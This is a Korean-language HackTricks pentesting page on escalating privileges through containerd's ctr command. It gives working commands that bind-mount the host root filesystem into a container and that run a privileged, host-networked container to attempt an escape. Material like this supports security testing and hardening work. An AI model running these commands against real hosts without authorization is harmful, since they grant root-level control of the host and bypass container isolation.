# <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd(ctr) 권한 상승

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>기본 정보

다음 링크에서 **컨테이너 스택에서 `containerd`와 `ctr`가 어떤 역할을 하는지** 알아보세요:

{{#ref}}
container-security/runtimes-and-engines.md
{{#endref}}

## PE 1

호스트에 containerd와 함께 제공되는 기본 CLI인 `ctr` 명령이 있는 경우:<sup>[[1]](#references)</sup>

```bash
which ctr
/usr/bin/ctr
```

containerd에서 인식하는 이미지를 나열할 수 있습니다:<sup>[[2]](#references)</sup>

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

그런 다음 **해당 이미지 중 하나를 실행하고 호스트 루트를 컨테이너 루트에 재귀적으로 바인드 마운트합니다**:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

## PE 2

권한 모드로 컨테이너를 실행하고 탈출을 시도해 보세요.\
호스트 네트워킹을 사용하는 권한 컨테이너는 다음과 같이 실행할 수 있습니다:<sup>[[5]](#references)[[6]](#references)</sup>

```bash
 ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

`--privileged`는 프로세스에 호출자의 실효 Linux 기능을 부여하고 여러 격리 제어를 해제하지만, 탈출 가능성은 환경에 따라 달라집니다. 탈출을 테스트하려면 다음 페이지에 언급된 기법을 사용하세요:<sup>[[5]](#references)</sup>

{{#ref}}
container-security/
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [containerd 시작하기](https://github.com/containerd/containerd/blob/main/docs/getting-started.md)
- [2] [ctr image 명령 구현](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/images/images.go)
- [3] [ctr run 명령 구현](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/run/run.go)
- [4] [Linux 커널 공유 하위 트리 문서](https://docs.kernel.org/filesystems/sharedsubtree.html)
- [5] [containerd OCI 패키지: `WithPrivileged`](https://pkg.go.dev/github.com/containerd/containerd%40v1.7.33/oci)
- [6] [containerd `ctr` 명령 플래그](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/commands.go)

{{#include ../../banners/hacktricks-training.md}}
